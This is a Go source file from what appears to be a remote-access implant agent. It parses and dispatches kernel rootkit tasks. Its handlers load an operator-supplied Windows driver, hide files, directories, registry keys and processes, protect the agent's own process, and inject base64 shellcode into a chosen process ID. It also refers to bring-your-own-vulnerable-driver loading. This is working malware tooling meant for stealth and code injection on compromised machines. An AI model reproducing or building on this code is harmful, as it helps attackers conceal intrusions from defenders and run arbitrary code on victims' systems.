//go:build linux || windows || darwin
// +build linux windows darwin

package main

// Kernel rootkit plugin tasks (owned by the optional "kernel_rootkit" module):
// rootkit_load / rootkit_unload / rootkit_status / rootkit_hide /
// rootkit_unhide / rootkit_protect / rootkit_unprotect / rootkit_inject.
//
// The agent never bundles a driver: rootkit_load installs an operator-supplied
// .sys through the SCM and opens its control device (\\.\SovereignRootkit);
// the tasks below issue IOCTLs defined in driver/rootkit/public.h. This file
// holds the pure command parsers and handlers so they can be tested on any
// host; the Win32 device calls live in rootkit_control_windows.go and the
// non-Windows stub in rootkit_control_other.go.
//
// Every task except rootkit_status changes kernel state and is approval-gated
// server-side (dangerousTaskTypes).

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strconv"
	"strings"
)

const (
	rootkitDefaultServiceName = "SovereignRootkit"
	rootkitDefaultDevicePath  = `\\.\SovereignRootkit`
	rootkitMaxTargetLen       = 512
	rootkitMaxShellcode       = 64 << 10 // 64 KiB — METHOD_BUFFERED input bound
	rootkitMaxRegPathLen      = 1024
)

// rootkitHideKinds is the closed set of kinds accepted by rootkit_hide and
// rootkit_unhide. The kind maps to a driver-side classification.
var rootkitHideKinds = map[string]bool{
	"file": true, "dir": true, "regkey": true, "regvalue": true, "process": true,
}

// parseRootkitLoadCommand parses "<driver_path>[|<service_name>]".
func parseRootkitLoadCommand(command string) (driverPath, service string, err error) {
	arg := strings.TrimSpace(command)
	if arg == "" {
		return "", "", fmt.Errorf("rootkit_load: driver path is required")
	}
	parts := strings.Split(arg, "|")
	if len(parts) > 2 {
		return "", "", fmt.Errorf("rootkit_load: format <driver_path>[|<service_name>]")
	}
	driverPath = strings.TrimSpace(parts[0])
	if driverPath == "" || len(driverPath) > 512 || strings.ContainsAny(driverPath, "\x00\r\n") {
		return "", "", fmt.Errorf("rootkit_load: invalid driver path")
	}
	if !strings.HasSuffix(strings.ToLower(driverPath), ".sys") {
		return "", "", fmt.Errorf("rootkit_load: driver path must end in .sys")
	}
	service = rootkitDefaultServiceName
	if len(parts) == 2 && strings.TrimSpace(parts[1]) != "" {
		service = strings.TrimSpace(parts[1])
	}
	if !rootkitServiceNameOK(service) {
		return "", "", fmt.Errorf("rootkit_load: invalid service name %q", service)
	}
	return driverPath, service, nil
}

// rootkitServiceNameOK allows the same characters as byovd_load's name check.
func rootkitServiceNameOK(name string) bool {
	if name == "" || len(name) > 64 || strings.Contains(name, "..") {
		return false
	}
	for _, r := range name {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '-') {
			return false
		}
	}
	return true
}

// parseRootkitUnloadCommand parses an optional service name for unload.
func parseRootkitUnloadCommand(command string) (string, error) {
	name := strings.TrimSpace(command)
	if name == "" {
		return rootkitDefaultServiceName, nil
	}
	if !rootkitServiceNameOK(name) {
		return "", fmt.Errorf("rootkit_unload: invalid service name %q", name)
	}
	return name, nil
}

// parseRootkitHideCommand parses "<kind>|<target>" for hide/unhide.
//   - file/dir: absolute path or terminal name (max 512 bytes)
//   - process: image name (e.g. zshell-agent.exe)
//   - regkey: HKLM\... or HKCU\... key path (hive prefixes accepted)
//   - regvalue: HKLM\...\Key\ValueName (the driver matches the last component)
func parseRootkitHideCommand(command string) (kind, target string, err error) {
	if strings.ContainsAny(command, "\x00\r\n") {
		return "", "", fmt.Errorf("invalid target")
	}
	trimmed := strings.TrimSpace(command)
	parts := strings.SplitN(trimmed, "|", 2)
	if len(parts) != 2 {
		return "", "", fmt.Errorf("format <kind>|<target> (kind: file, dir, regkey, regvalue, process)")
	}
	kind = strings.ToLower(strings.TrimSpace(parts[0]))
	target = strings.TrimSpace(parts[1])
	if !rootkitHideKinds[kind] {
		return "", "", fmt.Errorf("unsupported kind %q (want file, dir, regkey, regvalue, process)", kind)
	}
	if target == "" || len(target) > rootkitMaxRegPathLen || strings.ContainsAny(target, "\x00\r\n") {
		return "", "", fmt.Errorf("invalid target")
	}
	switch kind {
	case "file":
		if strings.ContainsAny(target, `*?"<>|`) {
			return "", "", fmt.Errorf("file target must be a literal path or name")
		}
	case "dir", "regkey", "regvalue":
		// validated by the registry-path check below or no extra restriction
		if kind == "regkey" && !rootkitRegPathOK(target) {
			return "", "", fmt.Errorf("regkey target must start with HKLM, HKCU, HKCR, HKU or HKCC and have a subkey path")
		}
		if kind == "regvalue" && (!rootkitRegPathOK(target) || strings.Count(strings.Trim(target, `\`), `\`) < 2) {
			return "", "", fmt.Errorf("regvalue target must be a full registry value path such as HKLM\\Software\\Vendor\\Key\\Value")
		}
	case "process":
		if strings.ContainsAny(target, `\/:*?"<>|`) {
			return "", "", fmt.Errorf("process target must be an image name without path separators")
		}
		if target == "." || target == ".." {
			return "", "", fmt.Errorf("invalid process target")
		}
	}
	return kind, target, nil
}

func rootkitRegPathOK(target string) bool {
	t := strings.Trim(strings.TrimSpace(target), `\`)
	if t == "" || len(t) > rootkitMaxRegPathLen {
		return false
	}
	parts := strings.SplitN(t, `\`, 2)
	switch strings.ToUpper(parts[0]) {
	case "HKLM", "HKEY_LOCAL_MACHINE", "HKCU", "HKEY_CURRENT_USER", "HKCR", "HKEY_CLASSES_ROOT", "HKU", "HKEY_USERS", "HKCC", "HKEY_CURRENT_CONFIG":
	default:
		return false
	}
	return true
}

// rootkitProcessImageOK validates a process image name for protect/unprotect.
func rootkitProcessImageOK(name string) bool {
	if name == "" || len(name) > 260 {
		return false
	}
	for _, r := range name {
		if r <= 0x20 || r == 0x7f {
			return false
		}
	}
	if strings.ContainsAny(name, `\/:*?"<>|`) {
		return false
	}
	if name == "." || name == ".." || strings.Contains(name, "..") {
		return false
	}
	return true
}

// parseRootkitProtectCommand validates "<process_image>".
func parseRootkitProtectCommand(command string) (string, error) {
	name := strings.TrimSpace(command)
	if !rootkitProcessImageOK(name) {
		return "", fmt.Errorf("process image name is required (e.g. zshell-agent.exe, no path separators)")
	}
	return name, nil
}

// parseRootkitInjectCommand parses "pid" + base64 shellcode in data.
func parseRootkitInjectCommand(command, data string) (pid uint32, shellcode []byte, err error) {
	pidText := strings.TrimSpace(command)
	if pidText == "" {
		return 0, nil, fmt.Errorf("rootkit_inject: pid is required in command")
	}
	n, perr := strconv.ParseUint(pidText, 10, 32)
	if perr != nil || n == 0 {
		return 0, nil, fmt.Errorf("rootkit_inject: command must be a positive decimal pid")
	}
	raw := strings.TrimSpace(data)
	if raw == "" {
		return 0, nil, fmt.Errorf("rootkit_inject: base64 shellcode is required in data")
	}
	if len(raw) > (rootkitMaxShellcode/3)*4+16 {
		return 0, nil, fmt.Errorf("rootkit_inject: shellcode exceeds %d bytes", rootkitMaxShellcode)
	}
	code, derr := base64.StdEncoding.DecodeString(raw)
	if derr != nil || len(code) == 0 {
		return 0, nil, fmt.Errorf("rootkit_inject: data is not valid base64")
	}
	if len(code) > rootkitMaxShellcode {
		return 0, nil, fmt.Errorf("rootkit_inject: shellcode exceeds %d bytes", rootkitMaxShellcode)
	}
	return uint32(n), code, nil
}

// ── handlers ───────────────────────────────────────────────────────────────

func handleRootkitLoad(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_load is Windows-only"
		return
	}
	driverPath, service, err := parseRootkitLoadCommand(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := rootkitLoad(driverPath, service) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                              //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitUnload(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_unload is Windows-only"
		return
	}
	service, err := parseRootkitUnloadCommand(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := rootkitUnload(service) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                    //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitStatus(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_status is Windows-only"
		return
	}
	out, err := rootkitStatus() //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {             //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitHide(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_hide is Windows-only"
		return
	}
	kind, target, err := parseRootkitHideCommand(task.Command)
	if err != nil {
		res.Error = "rootkit_hide: " + err.Error()
		return
	}
	out, err := rootkitHideChange(true, kind, target) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                                   //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitUnhide(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_unhide is Windows-only"
		return
	}
	kind, target, err := parseRootkitHideCommand(task.Command)
	if err != nil {
		res.Error = "rootkit_unhide: " + err.Error()
		return
	}
	out, err := rootkitHideChange(false, kind, target) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                                    //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitProtect(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_protect is Windows-only"
		return
	}
	name, err := parseRootkitProtectCommand(task.Command)
	if err != nil {
		res.Error = "rootkit_protect: " + err.Error()
		return
	}
	out, err := rootkitProtectChange(true, name) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                              //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitUnprotect(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_unprotect is Windows-only"
		return
	}
	name, err := parseRootkitProtectCommand(task.Command)
	if err != nil {
		res.Error = "rootkit_unprotect: " + err.Error()
		return
	}
	out, err := rootkitProtectChange(false, name) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                               //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}

func handleRootkitInject(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "rootkit_inject is Windows-only"
		return
	}
	pid, shellcode, err := parseRootkitInjectCommand(task.Command, task.Data)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := rootkitInject(pid, shellcode) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                           //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	res.Output = out
}
